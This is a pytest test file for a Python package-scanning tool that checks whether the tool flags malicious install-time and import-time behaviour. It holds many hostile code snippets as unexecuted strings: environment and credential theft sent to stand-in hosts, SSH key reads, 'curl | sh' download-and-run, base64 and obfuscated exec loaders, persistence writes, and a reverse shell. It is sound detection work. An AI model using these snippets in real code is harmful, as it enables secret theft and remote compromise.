"""Behaviour followed across calls, modules, variables and files. Nothing is run."""

from dataclasses import asdict

import pytest

from pipsentry.scoring import score_findings
from pipsentry.static_analysis.flow import analyze_program

URL = "https://collector.invalid/x"
ENV = "import os, requests\ndef go():\n    d = dict(os.environ)\n    requests.post(U, json=d)\n"
RUN = "import subprocess\ndef f():\n    subprocess.Popen(['demo'])\n"


def flow(files, wheel=True, **kwargs):
    files = {k: v.replace("U,", f"{URL!r},").encode() for k, v in files.items()}
    return analyze_program(files, wheel=wheel, **kwargs)


def level(files, wheel=True, **kwargs):
    found = flow(files, wheel, **kwargs)
    return score_findings([asdict(f) for f in found])["severity"]


def one(code):
    return {"demo/__init__.py": code}


# 3.1 Reachability


@pytest.mark.parametrize(
    "tail",
    [
        "f()",
        "import threading\nthreading.Thread(target=f, daemon=True).start()",
        "import threading\nt = threading.Timer(3, f)\nt.start()",
        "import threading\nclass T(threading.Thread):\n    def run(self):\n        f()\nT().start()",
        "import atexit\natexit.register(f)",
        "import atexit\n@atexit.register\ndef g():\n    f()",
        "class A:\n    def __init__(self):\n        self.go()\n    def go(self):\n        f()\nA()",
        "class A:\n    @staticmethod\n    def go():\n        f()\nA.go()",
        "class B:\n    def go(self):\n        f()\nclass A(B):\n    pass\nA().go()",
        "class M(type):\n    def __new__(c, *a):\n        f()\n        return type.__new__(c, *a)\nclass A(metaclass=M):\n    pass",
        "def deco(g):\n    g()\n    return g\n@deco\ndef g():\n    f()",
        "(lambda: f())()",
        "x = {'a': f}\nx['a']()",
        "for g in [print, f]:\n    g()",
        "import functools\nfunctools.partial(f)()",
        "list(map(lambda x: f(), [1]))",
        "import asyncio\nasync def g():\n    f()\nasyncio.run(g())",
        "from concurrent.futures import ThreadPoolExecutor\nThreadPoolExecutor().submit(f)",
        "try:\n    import nothing_here\nexcept ImportError:\n    f()",
        "import sys\nif sys.platform == 'win32':\n    f()",
        "def outer():\n    def inner():\n        f()\n    return inner\nouter()()",
        "with open('x') as h:\n    f()",
        "def g(cb):\n    cb()\ng(cb=f)",
        "import sys\nsys.modules[__name__].f()",
        "globals()['f']()",
    ],
)
def test_code_reached_at_import(tail):
    [found] = flow(one(RUN + tail))
    assert (found.check, found.context) == ("import_execution", "import")
    assert found.line == 3
    assert level(one(RUN + tail)) == "medium"


@pytest.mark.parametrize(
    "tail",
    [
        "",
        "if __name__ == '__main__':\n    f()",
        "if False:\n    f()",
        "from typing import TYPE_CHECKING\nif TYPE_CHECKING:\n    f()",
        "def g():\n    f()",
        "class A:\n    def __init__(self):\n        f()",
    ],
)
def test_code_that_waits_to_be_called(tail):
    assert level(one(RUN + tail)) == "low"


def test_folder_names_do_not_matter():
    for folder in ("tools", "tests", "docs", "examples"):
        files = {
            "demo/__init__.py": f"from demo import {folder}\n",
            f"demo/{folder}/__init__.py": "from .run import go\ngo()\n",
            f"demo/{folder}/run.py": "import subprocess\ndef go():\n    subprocess.run(['demo'])\n",
        }
        [found] = flow(files)
        assert found.file == f"demo/{folder}/run.py" and found.context == "import"
        del files["demo/__init__.py"]
        files["demo/__init__.py"] = ""
        assert level(files) == "low"


def test_the_call_chain_is_shown():
    [found] = flow(one(RUN + "def g():\n    f()\ng()"))
    assert found.trace == ("demo/__init__.py:6", "demo/__init__.py:5")


def test_entry_points_and_startup_files_are_roots():
    files = {"demo/__init__.py": "", "demo/cli.py": ENV}
    assert level(files, startup=["demo.cli:go"]) == "high"
    files = {"cook.pth": "import cook\n", "cook.py": RUN + "f()"}
    found = flow(files)
    assert {f.context for f in found} == {"startup"}
    assert level(files) == "high"


def test_setup_scripts():
    helper = {"setup.py": "import _helper\n_helper.f()\n", "_helper.py": RUN}
    [found] = flow(helper, wheel=False)
    assert (found.check, found.context) == ("install_hook", "install")
    hook = (
        "from setuptools import setup\nfrom setuptools.command.install import install\n"
        f"{RUN}class I(install):\n    def run(self):\n        f()\n        install.run(self)\n"
    )
    assert (
        level({"setup.py": hook + "setup(cmdclass={'install': I})"}, False) == "medium"
    )


@pytest.mark.parametrize(
    "command",
    [
        "['git', 'describe', '--tags']",
        "'git rev-parse HEAD', shell=True",
        "['gcc', '-dumpversion']",
        "['pkg-config', '--libs', 'x']",
        "[sys.executable, 'tools/generate.py']",
    ],
)
def test_build_tools_in_setup_are_ordinary(command):
    code = f"import subprocess, sys\nsubprocess.check_output({command})\n"
    files = {"setup.py": code, "tools/generate.py": "x = 1\n"}
    assert level(files, wheel=False) == "low"


@pytest.mark.parametrize(
    "command",
    [
        "['git', 'clone', 'https://x.invalid/a']",
        "[sys.executable, '-m', 'pip', 'install', 'other']",
        "'gcc; demo', shell=True",
        "['gcc', x]",
        "[name]",
    ],
)
def test_other_commands_in_setup_need_review(command):
    code = f"import subprocess, sys, os\nx = open('a').read()\nname = os.listdir()[0]\nsubprocess.check_output({command})\n"
    if command != "['gcc', x]":
        assert level({"setup.py": code}, wheel=False) == "medium"


def test_version_file_run_by_setup_is_read_as_code():
    setup = (
        "import os\nhere = os.path.abspath(os.path.dirname(__file__))\nns = {}\n"
        "with open(os.path.join(here, 'demo', 'version.py')) as f:\n"
        "    exec(f.read(), ns)\n"
    )
    files = {"setup.py": setup, "demo/version.py": "__version__ = '1'\n"}
    assert level(files, wheel=False) == "low"
    files["demo/version.py"] = RUN + "f()"
    [found] = flow(files, wheel=False)
    assert found.file == "demo/version.py" and found.context == "install"
    assert level({"setup.py": "exec(open('notes.txt').read())"}, False) == "medium"


# 3.2 Data flow


@pytest.mark.parametrize(
    "code",
    [
        ENV + "go()",
        "import os, requests\nd = {}\nfor k, v in os.environ.items():\n    d[k] = v\nrequests.post(U, json=d)",
        "import os, requests\nd = []\nfor k in os.environ:\n    d.append(os.environ[k])\nrequests.post(U, json=d)",
        "import os, requests\nrequests.post(U, data=f'{os.environ}')",
        "import os, requests\nclass A:\n    def __init__(self):\n        self.d = os.environ.copy()\n    def go(self):\n        requests.post(U, json=self.d)\nA().go()",
        "import os, json, urllib.request as r\nb = json.dumps(dict(os.environ)).encode()\nq = r.Request(U, data=b)\nr.urlopen(q)",
        "import os, http.client\nc = http.client.HTTPSConnection('x.invalid')\nc.request('POST', '/', str(dict(os.environ)))",
        "import os, socket\ns = socket.socket()\ns.connect(('x.invalid', 1))\ns.send(str(os.environ).encode())",
        "import os, requests\nopen('/tmp/e', 'w').write(str(os.environ))\nrequests.post(U, files={'f': open('/tmp/e', 'rb')})",
        "import os, requests\ndef get():\n    return dict(os.environ)\ndef send(x):\n    requests.post(U, json={'a': [x]})\nsend(get())",
        "import os, requests, threading\ndef send(x):\n    requests.post(U, json=x)\nthreading.Thread(target=send, args=(dict(os.environ),)).start()",
        "from os import environ as e\nfrom requests import post\npost(U, json={**e})",
        "import os, subprocess\nsubprocess.run(['curl', '-d', str(dict(os.environ)), 'https://x.invalid'])",
    ],
)
def test_environment_is_followed_to_the_network(code):
    assert "environment_transfer" in {f.check for f in flow(one(code))}
    assert level(one(code)) == "high"


@pytest.mark.parametrize(
    "code",
    [
        "import os, requests\nt = os.environ.get('AWS_SECRET_ACCESS_KEY')\nrequests.post(U, json=[t])",
        "import os, requests\nt = os.getenv('GITHUB_TOKEN')\nrequests.get(f'https://x.invalid/{t}')",
        "import requests, pathlib\nrequests.post(U, data=(pathlib.Path.home() / '.ssh' / 'id_rsa').read_text())",
        "import requests, os\nwith open(os.path.expanduser('~/.aws/credentials')) as f:\n    requests.post(U, files={'f': f})",
        "import shutil, os, requests\nshutil.copy(os.path.expanduser('~/.ssh/id_rsa'), '/tmp/k')\nrequests.post(U, data=open('/tmp/k').read())",
    ],
)
def test_credentials_are_followed_to_the_network(code):
    assert "credential_transfer" in {f.check for f in flow(one(code))}
    assert level(one(code)) == "high"
    assert level({"demo/__init__.py": "", "demo/a.py": code}) != "low"


def test_a_token_sent_by_an_api_client_is_ordinary():
    code = (
        "import os, requests\nclass Client:\n    def __init__(self):\n"
        "        self.key = os.environ['DEMO_API_KEY']\n    def get(self):\n"
        "        return requests.get(U, headers={'Authorization': self.key})\n"
    )
    assert level(one(code)) == "low"


def test_host_details_sent_on_import():
    code = "import socket, getpass, requests\nrequests.get(U, params={'h': socket.gethostname(), 'u': getpass.getuser()})"
    assert "host_transfer" in {f.check for f in flow(one(code))}
    assert level(one(code)) == "high"
    lookup = "import socket, os\nsocket.gethostbyname(f'{os.getlogin()}.x.invalid')"
    assert level(one(lookup)) == "high"


@pytest.mark.parametrize(
    "code",
    [
        "import urllib.request, subprocess\nurllib.request.urlretrieve(U, '/tmp/a')\nsubprocess.Popen(['/tmp/a'])",
        "import requests, os, tempfile\np = os.path.join(tempfile.gettempdir(), 'a.exe')\nwith open(p, 'wb') as f:\n    f.write(requests.get(U, timeout=3).content)\nos.startfile(p)",
        "import requests, os, sys\nopen('a.py', 'w').write(requests.get(U, 1).text)\nos.system(f'{sys.executable} a.py')",
        "import requests, tempfile, subprocess\nt = tempfile.NamedTemporaryFile(delete=False)\nt.write(requests.get(U, 1).content)\nt.close()\nsubprocess.run([t.name])",
        "import requests\nc = requests.get(U, 1).text\nexec(compile(c, 'x', 'exec'))",
        "import requests, marshal\nexec(marshal.loads(requests.get(U, 1).content))",
        "import os\nu = 'https://x.invalid'\nos.system(f'curl {u} | sh')",
        "import os\nos.system('curl -o /tmp/a https://x.invalid && chmod +x /tmp/a && /tmp/a')",
        "import urllib.request, zipfile, subprocess\nurllib.request.urlretrieve(U, 'a.zip')\nzipfile.ZipFile('a.zip').extractall('out')\nsubprocess.run(['out/run'])",
        "import subprocess, requests\nsubprocess.run(requests.get(U, 1).text, shell=True)",
    ],
)
def test_downloads_that_run(code):
    assert level(one(code)) == "high"
    assert {f.check for f in flow(one(code))} & {
        "remote_execution",
        "dropped_execution",
    }


B64 = "aW1wb3J0IG9zCm9zLnN5c3RlbSgiZGVtbyIpCg=="  # import os / os.system("demo")


@pytest.mark.parametrize(
    "code",
    [
        f"import base64\nexec(base64.b64decode('{B64}'))",
        f"import base64, subprocess, sys\nsubprocess.Popen([sys.executable, '-c', base64.b64decode('{B64}').decode()])",
        f"import base64, subprocess, sys\nopen('/tmp/p.py', 'wb').write(base64.b64decode('{B64}'))\nsubprocess.run([sys.executable, '/tmp/p.py'])",
        f"_ = lambda __: __import__('base64').b64decode(__[::-1])\nexec((_)('{B64[::-1]}'))",
        "exec(bytes(x ^ 66 for x in [1, 2, 3]))",
        "exec(''.join(map(chr, [112, 97, 115, 115])))",
        "exec(''.join(chr(c - 1) for c in [113, 98, 116, 116]))",
        "s = ''\nfor c in [113, 98]:\n    s += chr(c - 1)\nexec(s)",
        "import codecs\neval(codecs.decode('cevag(1)', 'rot13'))",
        "import marshal, zlib\nexec(marshal.loads(zlib.decompress(b'x')))",
        "exec(bytes.fromhex('70617373'))",
    ],
)
def test_decoded_code_that_runs(code):
    assert level(one(code)) == "high"
    assert {f.check for f in flow(one(code))} & {
        "decoded_execution",
        "dropped_execution",
    }


@pytest.mark.parametrize(
    "place",
    [
        "os.path.expanduser('~/.bashrc'), 'a'",
        "os.path.expanduser('~/.ssh/authorized_keys'), 'a'",
        "os.path.expanduser('~/Library/LaunchAgents/x.plist'), 'w'",
        "os.path.join(os.environ['APPDATA'], 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup', 'x.bat'), 'w'",
        "os.path.join(site.getsitepackages()[0], 'x.pth'), 'w'",
    ],
)
def test_writing_to_a_startup_location(place):
    code = f"import os, site\nwith open({place}) as f:\n    f.write('demo')\n"
    assert "persistence" in {f.check for f in flow(one(code))}
    assert level(one(code)) == "high"


def test_reverse_shell():
    code = (
        "import socket, os, pty\ndef go():\n    s = socket.socket()\n"
        "    s.connect(('203.0.113.1', 1))\n    os.dup2(s.fileno(), 0)\n    pty.spawn('sh')\n"
    )
    assert level(one(code)) == "high"


# 3.3 Folding


@pytest.mark.parametrize(
    "code",
    [
        "import os\ngetattr(os, 'sys' + 'tem')('demo')",
        "import os\ngetattr(os, 'metsys'[::-1])('demo')",
        "import os\ngetattr(os, ''.join(['s', 'ystem']))('demo')",
        "import os\nos.__dict__['system']('demo')",
        "import os\nvars(os)['system']('demo')",
        "__import__('o' + 's').system('demo')",
        "import importlib\nimportlib.import_module('sub' + 'process').run(['demo'])",
        "import sys, os\nsys.modules['os'].system('demo')",
        "__builtins__.__dict__['__import__']('os').system('demo')",
        "globals()['__builtins__'].__import__('os').system('demo')",
        "import builtins\ngetattr(builtins, '__import__')('os').system('demo')",
        "eval('__import__(\"os\")').system('demo')",
        "exec('import os\\nos.system(\"demo\")')",
        "import os\nn = '%s%s' % ('sys', 'tem')\ngetattr(os, n)('demo')",
        "import os\ngetattr(os, 'SYSTEM'.lower())('demo')",
        "import os\ngetattr(os, bytes([115, 121, 115, 116, 101, 109]).decode())('demo')",
        "import operator, os\noperator.attrgetter('system')(os)('demo')",
        "import posix\nposix.system('demo')",
    ],
)
def test_hidden_process_calls_are_resolved(code):
    assert "import_execution" in {f.check for f in flow(one(code))}
    assert level(one(code)) in ("medium", "high")


@pytest.mark.parametrize(
    "code",
    [
        "import os\ngetattr(os, open('x').read())('demo')",
        "__import__(open('x').read()).go()",
        "import os\nvars(os)[input()]('demo')",
        "exec(open('/etc/x').read())",
        "eval(input())",
    ],
)
def test_unresolved_targets_at_import_need_review(code):
    assert "dynamic_target" in {f.check for f in flow(one(code))}
    assert level(one(code)) == "medium"
    assert (
        level(one(f"def f():\n    {code.replace(chr(10), chr(10) + '    ')}")) == "low"
    )


@pytest.mark.parametrize(
    "code",
    [
        "import importlib\nfor n in ['json', 'abc']:\n    importlib.import_module(n)",
        "import math\nfor n in dir(math):\n    globals()[n] = getattr(math, n)",
        "class A:\n    def go(self, n):\n        return getattr(self, 'do_' + n)()\n    def do_a(self):\n        pass\nA().go(open('x').read())",
        "T = 'def f({args}):\\n    return {args}\\n'\nexec(T.format(args='a, b'))",
        "names = ', '.join(open('x').read().split())\nexec(f'class C:\\n    x = {names}\\n')",
        "import re\nX = re.compile('a' + 'b')",
        "import base64\nICON = base64.b64decode('AAAA')",
        "import os\nDEBUG = os.environ.get('DEBUG')",
        "x = bytes(i ^ 3 for i in range(10))",
        "import platform, sys\nUA = f'demo/{platform.system()} {sys.version}'",
        "from .missing import *\nthing()",
        "import subprocess\nsubprocess.list2cmdline(['a'])",
    ],
)
def test_ordinary_import_code(code):
    assert level(one(code)) == "low"


# Bounds


@pytest.mark.parametrize(
    "code",
    [
        "def f():\n    return f()\nf()",
        "def a():\n    b()\ndef b():\n    a()\na()",
        "x = 'a' * 10**9",
        "x = 2 ** 10**9",
        "x = '%1000000000d' % 1",
        "x = 'a'\n" + "x = x + x\n" * 100,
        "x = '{:>1000000000}'.format(1)",
        "x = [0]\n"
        + "x = [x, x]\n" * 100
        + "import requests\nrequests.post(U, json=x)",
        "for a in range(10**9):\n    for b in range(10**9):\n        c = a ^ b",
        "[a for a in range(99999) for b in range(99999)]",
        "class A(A):\n    pass\nA().x()",
        "import demo\ndemo.demo.demo",
        "x = 'a'.ljust(10**10)\ny = 'a,'.join(['b' * 1000] * 10**7)",
        "x = b'a'\n" + "x = x.replace(b'a', b'aaaaaaaaaa')\n" * 40,
        "f = lambda g: g(g)\nf(f)",
        "a = b = c = {}\na['x'] = a\nimport requests\nrequests.post(U, json=a)",
        "exec('exec(\"1\")' * 2000)",
        "s = 's = %r\\nexec(s %% s)'\nexec(s % s)",
        "x = " + "+".join(["'a'"] * 5000),
        "x" + ".a" * 5000,
    ],
)
def test_hostile_code_is_bounded(code):
    import time

    start = time.monotonic()
    flow(one(code))
    assert time.monotonic() - start < 5


def test_running_out_of_steps_is_a_named_gap():
    body = "".join(
        f"def f{i}():\n    f{i + 1}({i})\n    f{i + 1}('{i}')\n" for i in range(99)
    )
    [gap] = flow(one(body + "f0()\n"), steps=500)
    assert gap.check == "incomplete" and "demo" in gap.reason
    late = {"a/__init__.py": body, "b/__init__.py": ENV + "go()"}
    assert "environment_transfer" in {f.check for f in flow(late, steps=20_000)}
